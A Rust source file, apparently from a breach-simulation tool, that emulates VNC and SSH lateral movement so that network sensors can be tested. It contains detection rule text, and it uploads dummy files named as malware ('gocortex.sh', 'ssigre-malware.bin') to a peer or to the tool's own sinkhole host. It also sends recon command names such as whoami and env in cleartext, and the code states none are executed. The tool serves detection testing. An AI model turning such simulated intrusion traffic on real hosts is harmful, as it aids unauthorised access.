            detection: "Monitor for: VNC connections on port 5900, RFB protocol handshake patterns (RFB 003.008 banner), VNC Authentication exchanges with DES-encrypted responses, FramebufferUpdate messages, sustained VNC traffic over 45+ seconds, PointerEvent patterns, TightVNC file transfer messages (types 132/133), file upload requests with suspicious filenames (gocortex.sh, .bin extensions), large data transfers during VNC sessions, cleartext VNC protocol headers, file transfer within remote desktop sessions".to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec!["user".to_string()],
            voltron_only: true,
            matrix: Matrix::Enterprise,
        }
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            let id = self.info().id;
            if dry_run {
                return Ok(planned(config, id, "an RFB session", VNC_PROTO_PORT));
            }
            let password = config
                .parameters
                .get("vnc_password")
                .cloned()
                .unwrap_or_else(|| "signalbench".to_string());
            let ran = with_log(config, VNC_PROTO_LOG, |mut log| {
                let id = id.clone();
                async move {
                    say(&mut log, &format!("=== {id} {} ===", chrono::Local::now()));
                    if is_victim(config) {
                        return serve_rfb(config, VNC_PROTO_PORT, log, password).await;
                    }
                    let peer = config.voltron_peer.is_some();
                    let updates = if peer { u32::MAX } else { SINKHOLE_UPDATES };
                    let session: Attack =
                        Box::new(move |s, record| Box::pin(rfb_attack(s, record, log, password, updates)));
                    if peer {
                        return attack_victim(&id, config, VNC_PROTO_PORT, session).await;
                    }
                    let sent = attack_sinkhole(&id, SINKHOLE_LOOKUP_DOMAIN, VNC_PROTO_PORT, session).await?;
                    Ok(format!("{sent} (as sent: the sinkhole acknowledges no file)"))
                }
            })
            .await?;
            Ok(done(ran, id))
        })
    }

    fn cleanup<'a>(&'a self, artifacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move {
            crate::utils::remove_artifacts(artifacts)
        })
    }
}

pub struct SshProtoLateralMovement {}

#[async_trait]
impl AttackTechnique for SshProtoLateralMovement {
    fn info(&self) -> Technique {
        Technique {
            id: "T1021.004-PROTO".to_string(),
            name: "SSH Protocol Lateral Movement".to_string(),
            description: "An SSH-like exchange between two Voltron peers on port 2222: real SSH version lines (SSH-2.0-SignalBench_SSH_1.0 and SSH-2.0-SignalBench_Client_1.0), then no SSH -- no key exchange, authentication, encryption or channels: 256 zero bytes each way where the key exchange would be, the line 'password authentication' answered 'Authentication successful', and for 45 seconds a command name every two seconds (whoami, uname -a, id, pwd, env), each answered 'Shell output data'. Nothing is authenticated and no command is run. A sensor sees SSH banners on a non-standard port followed by cleartext that is not SSH. The victim listens on its own address on the hive's network, for the attacker alone; the hive says FLOW PROVEN only when both ends report the same connection and messages. With no victim named (the default, and `signalbench run`) the attacker tries the sinkhole, sinkhole.signalbench.sigre.xyz:2222 (no fallback address, never port 22), which has no such service today: the run then fails, saying that nothing answered.".to_string(),
            category: "lateral_movement".to_string(),
            parameters: vec![
                TechniqueParameter {
                    name: "log_file".to_string(),
                    description: "Path to save the log of the exchange".to_string(),
                    required: false,
                    default: Some(SSH_PROTO_LOG.to_string()),
                },
            ],
            detection: "Monitor for: SSH-2.0 version lines on port 2222 (a non-standard SSH port), the SignalBench names in them, a connection that opens with SSH version lines and continues in cleartext without a key exchange (no KEXINIT), command names and output in cleartext on it, a 45-second session from a process that is not an SSH client or server".to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec!["user".to_string()],
            voltron_only: true,
            matrix: Matrix::Enterprise,
        }
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            let id = self.info().id;
            if dry_run {
                return Ok(planned(config, id, "an SSH-like exchange", SSH_PROTO_PORT));
            }
            let ran = with_log(config, SSH_PROTO_LOG, |mut log| {
                let id = id.clone();
                async move {
                    say(&mut log, &format!("=== {id} {} ===", chrono::Local::now()));
                    if is_victim(config) {
                        let session = to_its_end(log, |s, log, report| Box::pin(ssh_serve(s, log, report)));
                        return serve_attacker(config, "SSH-like", SSH_PROTO_PORT, session).await;
                    }
                    let session: Attack = Box::new(move |s, record| Box::pin(ssh_attack(s, record, log)));
                    if config.voltron_peer.is_some() {
                        return attack_victim(&id, config, SSH_PROTO_PORT, session).await;
                    }
                    attack_sinkhole(&id, SINKHOLE_LOOKUP_DOMAIN, SSH_PROTO_PORT, session).await.map_err(|e| {
                        format!(
                            "{e} -- the sinkhole has no service for this exchange today (its port 22 is its host's \
                             own SSH, never tried); name a victim to run it peer to peer"
                        )
                    })
                }
            })
            .await?;
            Ok(done(ran, id))
        })
    }

    fn cleanup<'a>(&'a self, artifacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move {
            crate::utils::remove_artifacts(artifacts)
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// A PROTO run's log is owner-only, never written over an existing file,
    /// and gone after a run that ends in an error (nothing names it then).
    #[tokio::test]
    async fn a_proto_log_is_private_and_a_failed_run_leaves_none() {
        use std::os::unix::fs::PermissionsExt;
        let dir = tempfile::tempdir().unwrap();
        let default = dir.path().join("proto.log").to_string_lossy().into_owned();
        let config = TechniqueConfig::default();
        let failed = with_log(&config, &default, |_| async { Err("refused".to_string()) }).await;
        assert_eq!(failed.unwrap_err(), "refused");
        assert!(std::fs::read_dir(dir.path()).unwrap().next().is_none(), "a failed run left its log");
        let write = |mut log: File| async move {
            writeln!(log, "run").map_err(|e| e.to_string())?;
            Ok("done".to_string())
        };
        let (message, first) = with_log(&config, &default, write).await.unwrap();
        assert_eq!((message.as_str(), first.as_str()), ("done", default.as_str()));
        assert_eq!(std::fs::metadata(&first).unwrap().permissions().mode() & 0o777, 0o600);
        // The first run's log is kept (both roles on one host, --no-cleanup):
        // the next run logs beside it.
        let (_, second) = with_log(&config, &default, write).await.unwrap();
        assert_ne!(first, second);
        assert_eq!(std::fs::read_to_string(&first).unwrap(), "run\n");
        VncProtoLateralMovement {}.cleanup(&[first, second]).await.unwrap();
        assert!(std::fs::read_dir(dir.path()).unwrap().next().is_none());
        let stuck = vec![dir.path().join("pam_unix.so").to_string_lossy().into_owned()];
        std::fs::write(&stuck[0], "a protected name").unwrap();
        assert!(SshProtoLateralMovement {}.cleanup(&stuck).await.is_err(), "a cleanup that removed nothing said Ok");
    }

    /// A connection on loopback: the victim's end and the attacker's.
    async fn pair() -> (TcpStream, TcpStream) {
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let attacker = TcpStream::connect(listener.local_addr().unwrap()).await.unwrap();
        (listener.accept().await.unwrap().0, attacker)
    }

    /// Neither a client that says nothing nor one that never ends its
    /// session holds a victim: the reads are bounded, and the whole.
    #[tokio::test]
    async fn a_victims_reads_and_its_session_are_bounded() {
        let dir = tempfile::tempdir().unwrap();
        let log = |name: &str| File::create(dir.path().join(name)).unwrap();
        let silent = async {
            let (victim, _attacker) = pair().await;
            let session = to_its_end(log("silent"), |s, log, report| Box::pin(ssh_serve(s, log, report)));
            let mut report = DeviceReport::default();
            let ended = session(victim, Instant::now() + Duration::from_secs(60), &mut report).await;
            // The attacker's own wait for the confirmation, and 5 s.
            assert_eq!(ended, "reading the client's version line: no answer in 15 s");
            assert!(!report.complete);
        };
        let endless = async {
            let (victim, mut attacker) = pair().await;
            let session = to_its_end(log("endless"), |s, log, report| Box::pin(ssh_serve(s, log, report)));
            tokio::spawn(async move {
                let opening = [SSH_CLIENT, SSH_ZEROS, SSH_PASSWORD].concat();
                attacker.write_all(&opening).await.unwrap();
                while attacker.write_all(b"id\n").await.is_ok() {
                    sleep(Duration::from_millis(50)).await;
                }
            });
            let mut report = DeviceReport::default();
            let began = Instant::now();
            let ended = session(victim, began + Duration::from_millis(700), &mut report).await;
            assert_eq!(ended, "the deadline passed");
            assert!(began.elapsed() < Duration::from_secs(10), "{:?} past it", began.elapsed());
            assert!(report.requests > 3 && !report.complete, "{report:?}");
        };
        tokio::join!(silent, endless);
    }

    /// A server that answers as the sinkhole's handle_vnc does: 24 bits a
    /// pixel, any VNC Authentication response, `updates` updates and then
    /// silence, nothing to an upload; the uploads it read, by name and size.
    async fn responder(listener: tokio::net::TcpListener, updates: u32) -> Vec<(String, usize)> {
        let mut s = listener.accept().await.unwrap().0;
        async fn read<const N: usize>(s: &mut TcpStream) -> [u8; N] {
            let mut b = [0u8; N];
            s.read_exact(&mut b).await.unwrap();
            b
        }
        s.write_all(b"RFB 003.008\n").await.unwrap();
        assert_eq!(&read::<12>(&mut s).await, b"RFB 003.008\n");
        s.write_all(&[1, 2]).await.unwrap();
        assert_eq!(read::<1>(&mut s).await, [2]);
        s.write_all(&[7; 16]).await.unwrap();
        read::<16>(&mut s).await;
        s.write_all(&[0; 4]).await.unwrap();
        read::<1>(&mut s).await;
        let mut init = RfbServerInit::new("SignalBench VNC Server".to_string());
        init.bits_per_pixel = 24;
        s.write_all(&init.to_bytes()).await.unwrap();
        let (mut answered, mut files) = (0, Vec::new());
        let mut kind = [0u8; 1];
        while s.read(&mut kind).await.unwrap() == 1 {
            match kind[0] {
                3 => {
                    read::<9>(&mut s).await;
                    if answered < updates {
                        let mut update = vec![0u8, 0, 0, 1, 0, 0, 0, 0, 0, 100, 0, 100, 0, 0, 0, 0];
                        update.resize(16 + 100 * 100 * 3, 0);
                        s.write_all(&update).await.unwrap();
                        answered += 1;
                    }
                }
                5 => drop(read::<5>(&mut s).await),
                132 => {
                    let head = read::<7>(&mut s).await;
                    let mut name = vec![0u8; usize::from(u16::from_be_bytes([head[1], head[2]]))];
                    s.read_exact(&mut name).await.unwrap();
                    files.push((String::from_utf8(name).unwrap(), 0));
                }
                133 => {
                    let head = read::<5>(&mut s).await;
                    let mut data = vec![0u8; usize::from(u16::from_be_bytes([head[3], head[4]]))];
                    s.read_exact(&mut data).await.unwrap();
                    files.last_mut().unwrap().1 += data.len();
                }
                other => panic!("message type {other}"),
            }
        }
        files
    }

    /// With no victim the VNC session, both uploads included, goes to the
    /// sinkhole, and outlasts the updates the sinkhole answers.
    #[tokio::test]
    async fn with_no_victim_the_vnc_session_and_its_uploads_go_to_the_sinkhole() {
        let dir = tempfile::tempdir().unwrap();
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let port = listener.local_addr().unwrap().port();
        let sinkhole = tokio::spawn(responder(listener, 6));
        let log = File::create(dir.path().join("log")).unwrap();
        let session: Attack = Box::new(move |s, record| Box::pin(rfb_attack(s, record, log, "signalbench".into(), 5)));
        let said = attack_sinkhole("T1021.005-PROTO", "127.0.0.1", port, session).await.unwrap();
        assert!(said.starts_with(&format!("127.0.0.1:{port}: RFB session of 1 s: 5 update request(s)")), "{said}");
        assert!(said.contains("gocortex.sh (8192 bytes") && said.contains("ssigre-malware.bin (24576 bytes"), "{said}");
        let files = sinkhole.await.unwrap();
        assert_eq!(files, [("gocortex.sh".to_string(), 8192), ("ssigre-malware.bin".to_string(), 24576)]);
        const { assert!(SINKHOLE_UPDATES < 64, "the sinkhole answers 64 updates a session") };
    }

    /// Nothing there: said as it is, and no other address or port is tried.
    #[tokio::test]
    async fn an_ssh_like_run_that_nothing_answers_says_so() {
        let dir = tempfile::tempdir().unwrap();
        let free = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap().local_addr().unwrap().port();
        let attempt = |host: &'static str, name: &str| {
            let log = File::create(dir.path().join(name)).unwrap();
            let session: Attack = Box::new(move |s, record| Box::pin(ssh_attack(s, record, log)));
            attack_sinkhole("T1021.004-PROTO", host, free, session)
        };
        let e = attempt("127.0.0.1", "refused").await.unwrap_err();
        assert!(e.starts_with(&format!("127.0.0.1:{free}: nothing answered: ")), "{e}");
        let e = attempt(SINKHOLE_IP_FALLBACK, "fallback").await.unwrap_err();
        assert!(e.ends_with("a third party's sinkhole (a DNS security policy?): not contacted"), "{e}");
    }

    /// Both techniques with no victim, standalone or dispatched: planned
    /// against the sinkhole's name and their own ports.
    #[tokio::test]
    async fn with_no_victim_both_are_planned_against_the_sinkhole() {
        let config = TechniqueConfig::default();
        let vnc = VncProtoLateralMovement {}.execute(&config, true).await.unwrap().message;
        assert!(vnc.contains("connect to the sinkhole at sinkhole.signalbench.sigre.xyz:5900 (no victim named)"), "{vnc}");
        let ssh = SshProtoLateralMovement {}.execute(&config, true).await.unwrap().message;
        assert!(ssh.contains("connect to the sinkhole at sinkhole.signalbench.sigre.xyz:2222 (no victim named)"), "{ssh}");
    }

    /// What a sensor keys on: the session's length and upload times, the
    /// TightVNC messages, the files and the SSH-like lines.
    #[test]
    fn the_live_pace_and_the_wire_bytes() {
        assert_eq!(LIVE.session, Duration::from_secs(45));
        assert_eq!(LIVE.uploads_at, [Duration::from_secs(10), Duration::from_secs(20)]);
        assert_eq!((LIVE.vnc_step, LIVE.ssh_step), (Duration::from_millis(500), Duration::from_secs(2)));
        assert_eq!(build_tightvnc_upload_request("a.sh", 0), b"\x84\x00\x00\x04\x00\x00\x00\x00a.sh");
        assert_eq!(build_tightvnc_upload_data(b"xyz", 0), b"\x85\x00\x00\x03\x00\x03xyz");
        assert_eq!(rfb_client::update_request(true, 100, 100), [3, 1, 0, 0, 0, 0, 0, 100, 0, 100]);
        let [(script, body), (binary, elf)] = payloads();
        assert_eq!((script, body.len(), binary, elf.len()), ("gocortex.sh", 8192, "ssigre-malware.bin", 24576));
        assert!(body.starts_with(b"#!/bin/bash\n# GoCortex lateral movement payload\n") && body.ends_with(b"####"));
        assert!(elf.starts_with(b"\x7fELF\x02\x01\x01\x00") && elf[8..].iter().any(|b| *b != 0));
        assert_eq!((SSH_SERVER, SSH_CLIENT), (&b"SSH-2.0-SignalBench_SSH_1.0\r\n"[..], &b"SSH-2.0-SignalBench_Client_1.0\r\n"[..]));
    }

    #[test]
    fn the_server_init_pixel_format_is_one_rfc_6143_allows() {
        let init = RfbServerInit::new("SignalBench VNC Server".to_string()).to_bytes();
        assert!(matches!(init[4], 8 | 16 | 32), "bits per pixel {}", init[4]);
        assert_eq!(init[5], 24, "depth");
        assert_eq!(init[7], 1, "true colour");
        assert_eq!(&init[..4], &[4, 0, 3, 0], "1024x768");
    }
}
